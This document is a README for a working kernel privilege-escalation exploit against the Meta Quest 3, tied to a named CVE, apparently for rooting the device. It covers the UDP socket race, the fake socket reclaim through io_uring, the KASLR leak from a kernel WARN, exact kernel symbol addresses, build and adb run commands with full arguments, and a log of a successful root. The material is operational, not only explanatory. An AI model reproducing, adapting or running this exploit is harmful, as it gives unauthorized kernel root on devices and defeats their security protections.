# Cranberry Quest 3 Root - CVE-2026-98276

Zero-capability unprivileged kernel LPE for Meta Quest 3 (`eureka`) on build
`53145330044500520` (kernel `5.10.252-ge3ce31dc3774`).

## Verified results

A fresh process launched from `adb shell` (`uid=2000(shell)`, `u:r:shell:s0`,
SELinux Enforcing, no capabilities) obtained `uid=0` on three independent
fresh boots. Boot 3 used the adaptive D estimator and multi-round re-grooming
described below:

| Boot ID | KASLR slide | Stage 1 | Stage 2 / root | Root TID | Run elapsed | SELinux after |
| --- | --- | --- | --- | --- | --- | --- |
| `0846fa86-925c-4327-ac4a-594faa668497` | `0x2356000000` | attempt 212 | attempt 284 | 6804 | - | Enforcing |
| `1c3445b7-fd50-4ce9-904f-c5679baff204` | `0x2b40800000` | attempt 14 | attempt 117 | 6463 | - | Enforcing |
| `fe9a628e-0a02-4e35-b644-6a4633a878b1` | `0x22e0200000` | attempt 61 | attempt 64 | 12998 | 188 ms | Enforcing |

The boot-3 root run was performed with the instrumented development build
`cve98276_udpwrite_probe` (SHA-256
`024a731e5eecc1ae4dfc1df5d7e2e8584e3d409947ec8eca36024b50c02193f4`), which
carries the same race and stage-2 path plus extra diagnostics. The validated
adaptive/multi-round tuning is ported into `udpwrite.rs`.

## Target

- Device: Meta Quest 3 (`eureka`), user build `53145330044500520`
- Kernel: `5.10.252-ge3ce31dc3774 #1 SMP PREEMPT Thu Dec 24 18:50:39 PST 2026` (`aarch64`)
- Starting context: `adb shell`, `uid=2000(shell)`, `u:r:shell:s0`, no capabilities
- SELinux: `Enforcing` before, during, and after the run

## How it works

- **Stage 1 - task pointer leak.** Triggers the CVE-2026-98276 UDP socket
  lifetime race and reclaims the freed order-3 slab page with a populated
  `io_uring` mapping holding a fake `struct sock`. The fake socket's
  `sk_data_ready` points at CFI jump-table entry 22 (`sk_stream_kill_queues`).
  Its queue-head WARN dumps `x19 = sk` and `x21 = x22 = current task` to the
  kernel log. The exploit reads the WARN with `logcat -b kernel -d`, matching
  the CPU5 worker TID, and accepts the task pointer when it is valid.
- **Stage 2 - credential swap.** Repeats the race with `sk_data_ready` pointing
  at CFI entry 62 (`udp_lib_unhash`). The hlist unlink writes `init_cred` into
  the worker task's `real_cred` and `cred`. The worker then observes
  `uid/euid = 0`, normalizes with raw `setresgid(0,0,0)` and
  `setresuid(0,0,0)`, and signals completion without writing to stdout because
  its SELinux SID is now `u:r:kernel:s0`.
- The main thread reads `/proc/self/task/<root_tid>/status` and
  `attr/current` and prints the proof. The main thread stays in
  `u:r:shell:s0`.

### Adaptive D estimator

Phase 1 races `bind()` on CPU1 against the timestamp ioctl on CPUs 2-5. After
each completed phase-1 round, for each on-time ioctl CPU `k` (CPU `2+k`), the
exploit estimates the delay that would have aligned the overlap:

```text
sample_k = bind_ns - ioctl_ns + l1 - lk - k * stagger_ns
D_next   = median(sample_k for on-time CPUs)
```

A rolling window of the last `adapt_win` (default 5) samples is used, and the
median of the window becomes `D` for the next attempt. This tracks syscall
duration drift instead of relying on a fixed `D`.

### Multi-round re-grooming

The hard `RLIMIT_NOFILE` limit is 32768, so one groom can keep about 1260
sockets. Grooming `slabs=200` sockets costs roughly 50 ms and gives 197 usable
kept sockets per round. Worker threads are spawned once and stay alive across
rounds. If a round exhausts its kept sockets without a stage-1 hit or stage-2
root, the remaining kept fds are closed and a fresh batch is allocated, up to
`rounds` (default 8), while respecting the global `max_attempts` budget. The
`stage`, leaked `task_ptr`, and `held` io_uring mappings persist across rounds.

### Tuning validation (probe-only runs, no credential swap)

- Adaptive `D`, `slabs=1200`, `rounds=1`: 24/24 runs hit stage 1, attempts
  4-929, total process elapsed 349-1293 ms.
- Adaptive `D`, `slabs=200`, `rounds=6..8`: 26/26 runs hit stage 1, total
  process elapsed 119-687 ms. 23 hit in round 0; 3 missed round 0 and hit in
  round 1 (at global attempts 245, 289, and 296).
- Fixed-`D` forced-miss test with `slabs=400`, `rounds=3`, `max_attempts=1200`:
  1191 attempts across 3 rounds, 0 hits, 0 bind/attach/uring errors, confirming
  re-groom and cleanup behavior.

### Boot-specific constants

Live addresses depend on the KASLR slide and are guarded by `EXPECTED_BOOT_ID`:

```text
EXPECTED_BOOT_ID    "fe9a628e-0a02-4e35-b644-6a4633a878b1"
DEFAULT_TARGET      0xffffffe2ea918810  (modprobe_path + 0x80)
DEFAULT_CALLBACK    0xffffffe2e963fa48  (CFI entry 22 -> sk_stream_kill_queues)
ZERO_PAGE_PTR       0xffffffe2eaafd000  (empty_zero_page)
CFI_UDP_LIB_UNHASH  0xffffffe2e963fb88  (CFI entry 62 -> udp_lib_unhash)
UDP_PROT            0xffffffe2eaa475b8
INIT_NET            0xffffffe2eaa4e840
INIT_CRED           0xffffffe2ea9d9d28
```

`DEFAULT_TARGET = modprobe_path + 0x80` lies inside the 256-byte
`modprobe_path` buffer past its NUL terminator, so the mandatory
`__skb_queue_tail` `q->prev` store lands on a harmless writable address.

The KASLR slide is derived from the `process_preds+0x6c8` tracepoint-filter WARN:
its `x28` register holds `_ctype`. With static `_ctype` at
`0xffffffc009ee1d38`, the slide must be 2 MiB aligned. For boot 3:

```text
0xffffffe2ea0e1d38 - 0xffffffc009ee1d38 = 0x22e0200000
```

Update these constants whenever the boot ID or KASLR slide changes. Pass
`target` and `callback` on the command line as plain hexadecimal without
underscores.

### Static symbol addresses

| Symbol | Static address |
| --- | --- |
| `_ctype` | `0xffffffc009ee1d38` |
| `modprobe_path + 0x80` | `0xffffffc00a718810` |
| CFI entry 22 (`sk_stream_kill_queues`) | `0xffffffc00943fa48` |
| CFI entry 62 (`udp_lib_unhash`) | `0xffffffc00943fb88` |
| `empty_zero_page` | `0xffffffc00a8fd000` |
| `udp_prot` | `0xffffffc00a8475b8` |
| `init_net` | `0xffffffc00a84e840` |
| `init_cred` | `0xffffffc00a7d9d28` |

Add the KASLR slide to each static address to obtain the live value.

### Fresh-boot procedure

1. After a reboot, confirm the build, kernel, SELinux state, and boot ID
   before relying on prior observations.
2. Trigger the `process_preds+0x6c8` WARN with the tracepoint filter helper
   (`cve98276_filterprobe2`; validated helper SHA-256
   `343771e9a7429ce899b42a13d004155a143fc460fdcccaeffcfca0a144013b82`).
   The helper opens tracepoint 56 with `exclude_kernel=1` and applies
   malformed filters through `PERF_EVENT_IOC_SET_FILTER`.
3. Read the WARN with `adb shell logcat -b kernel -d`, take `x28` as the
   live `_ctype` pointer, and compute:

   ```text
   slide = live_x28 - 0xffffffc009ee1d38
   ```

   Reject the result if the slide is not 2 MiB aligned.
4. Update `EXPECTED_BOOT_ID` and all live constants in `udpwrite.rs`
   (`static + slide`), rebuild, and run the exploit once.
5. After a successful root swap, reboot before running again.

## Build

Validated with the Rust `aarch64-unknown-linux-musl` target and `rust-lld`:

```powershell
$t = rustc --print sysroot
$lld = "$t\lib\rustlib\x86_64-pc-windows-msvc\bin\rust-lld.exe"
rustc -O --target aarch64-unknown-linux-musl -C "linker=$lld" -C linker-flavor=ld.lld -C strip=symbols -C panic=abort udpwrite.rs -o cve98276_udpwrite.exe
```

The boot-2 binary had SHA-256
`a62e72cd489d35ced80c419e369de974a730e595984a892bbe724aba7a14bad9`. The
boot-3-proof probe binary had SHA-256
`024a731e5eecc1ae4dfc1df5d7e2e8584e3d409947ec8eca36024b50c02193f4`. The
updated repository source with adaptive D and multi-round grooming compiled to
a 507,056-byte binary with SHA-256
`8ec5760c1db15b7b0c5eb758c1e000de8e7b910a143f387372b8e067ad350dc`; its
boot-ID guard was smoke-tested after a reboot on boot
`8b682909-28c6-49cd-896e-bf984b123ef3` and aborted as expected before any
exploit activity.

## Run

```sh
adb push cve98276_udpwrite.exe /data/local/tmp/cve98276_udpwrite
adb shell chmod 755 /data/local/tmp/cve98276_udpwrite
adb shell /data/local/tmp/cve98276_udpwrite 1600 600 100 30000 200 20000 5000 100000 200 1 0xffffffe2ea918810 0xffffffe2e963fa48 1 1 8 1 5
```

Arguments:

```text
max_attempts D_ns stagger_ns Tclose_ns calls lead1_ns lead2_ns extra_ns slabs first_t target callback mode warm rounds adapt adapt_win
```

`rounds`, `adapt`, and `adapt_win` are optional trailing arguments defaulting
to `8`, `1`, and `5`. With `adapt=1`, `D_ns` is used for the first attempt and
the rolling adaptive median is used afterward. For another boot, replace
`target` and `callback` (and the source constants) with that boot's live
addresses derived from its KASLR slide.

## Evidence (boot 3 excerpt)

```text
BOOT_ID actual=fe9a628e-0a02-4e35-b644-6a4633a878b1 expected=fe9a628e-0a02-4e35-b644-6a4633a878b1 match=true elapsed_ms=0
RECLAIM start max_attempts=1600 D_ns=600 stagger_ns=100 Tclose_ns=30000 calls=200 lead1_ns=20000 lead2_ns=5000 extra_ns=100000 slabs=200 first_t=1 target=0xffffffe2ea918810 callback=0xffffffe2e963fa48 mode=1 warm=1 probe=0 verbose=0 warm2k=0 d_step_ns=0 d_mod=40 rmode=0 rit=12 rounds=8 adapt=1 adapt_win=5 cntfrq=19200000 enforce_before=1 freqs=691200,691200,1920000,1920000,1920000,1920000 elapsed_ms=0
GROOM round=0 slabs=200 objs=5200 alloc_fail=0 std_alloc_us=13214 std_free_us=36279 keep_fds=200 d_hist=[] elapsed_ms=49
THREADS_READY elapsed_ms=61
STAGE1_HIT att=61 t=62 enforce=1 mism=5 pid=12992 worker_tid=12998 elapsed_ms=136
STAGE1_PARSE pid=12992 worker_tid=12998 tries=1 parse_us=49277 found=true elapsed_ms=185
STAGE1_LEAK pid=12992 worker_tid=12998 task=0xffffff88b0560000 x22=0xffffff88b0560000 fake_sk=0xffffff87956e1c80 valid=1 raw_err=0 real_cred_target=0xffffff88b0560770 cred_target=0xffffff88b0560778 elapsed_ms=185
STAGE2_ARMED att=61 next_t=63 callback=0xffffffe2e963fb88 real_cred_target=0xffffff88b0560770 cred_target=0xffffff88b0560778 elapsed_ms=185
STAGE2_HIT att=64 t=65 enforce=1 mism=8 root_flag=true root_done=true elapsed_ms=188
ROOT_RESULT att=64 t=65 root_flag=true root_done=true root_tid=12998 uid_before=0 euid_before=0 gid_before=-1336539272 egid_before=0 setresgid_ret=0 setresgid_errno=0 setresuid_ret=0 setresuid_errno=0 uid_after=0 euid_after=0 gid_after=0 egid_after=0 enforce=1 elapsed_ms=188
ROOT_THREAD_STATUS Name:	cve98276_udpwri
ROOT_THREAD_STATUS Uid:	0	0	0	0
ROOT_THREAD_STATUS Gid:	0	0	0	0
ROOT_THREAD_STATUS CapPrm:	000001ffffffffff
ROOT_THREAD_STATUS CapEff:	000001ffffffffff
ROOT_THREAD_STATUS CapBnd:	000001ffffffffff
ROOT_THREAD_STATUS NoNewPrivs:	0
ROOT_THREAD_STATUS Seccomp:	0
ROOT_THREAD_CONTEXT path=/proc/self/task/12998/attr/current value=u:r:kernel:s0
RECLAIM done attempts=65 total_mismatch_attempts=2 bind_errs=0 attach_errs=0 uring_errs=0 held=2 enforce_after=1 now_ns=7820117774479 elapsed_ms=188 rounds_done=65
```

In the instrumented probe, `rounds_done` printed the global attempt counter;
the clean repository port prints the actual completed-round count.

### Post-run checks

- Kernel log before and after the boot-3 success gained exactly one WARNING:
  `WARNING: CPU: 5 PID: 12998 at net/core/stream.c:206 sk_stream_kill_queues`
  with `x21=x22=0xffffff88b0560000` and `x19=0xffffff87956e1c80`, matching the
  leaked task pointer and fake socket. No BUG, Oops, or panic lines appeared.
- SELinux stayed `Enforcing`; the shell stayed `uid=2000(shell)` in
  `u:r:shell:s0`, and the rooted worker thread showed `uid=0`, full permitted
  capabilities, and `u:r:kernel:s0`.
- The device was rebooted immediately after the successful run to reset
  `init_cred.usage`. The post-reboot boot ID is
  `8b682909-28c6-49cd-896e-bf984b123ef3`, SELinux Enforcing.
- Earlier boot-2 checks: the kernel log contained only the expected
  `sk_stream_kill_queues` WARN plus the earlier `process_preds` WARN, and a
  120-second monitor after boot-2 success kept the boot ID, SELinux Enforcing,
  and shell context unchanged. A 70-second monitor after boot-1 success
  likewise stayed on boot `0846fa86-925c-4327-ac4a-594faa668497` with SELinux
  `Enforcing`.

## Operational limits

- **One credential swap per boot.** `init_cred.usage` starts at 4; each
  completed swap (`commit_creds`, then `exit_creds` when the process exits)
  drops it by 2. After a successful run, reboot before running again. A second
  swap on the same boot can drive the refcount to zero and free the static
  `init_cred` through `put_cred_rcu`.
- Only the worker thread receives the `init_cred` pointers; the main thread
  remains in the shell context and reports the proof. Do not write to stdout
  from the rooted worker thread.
- The `sk_stream_kill_queues` WARN at `net/core/stream.c:206` is expected; it is
  part of stage 1's leak mechanism.
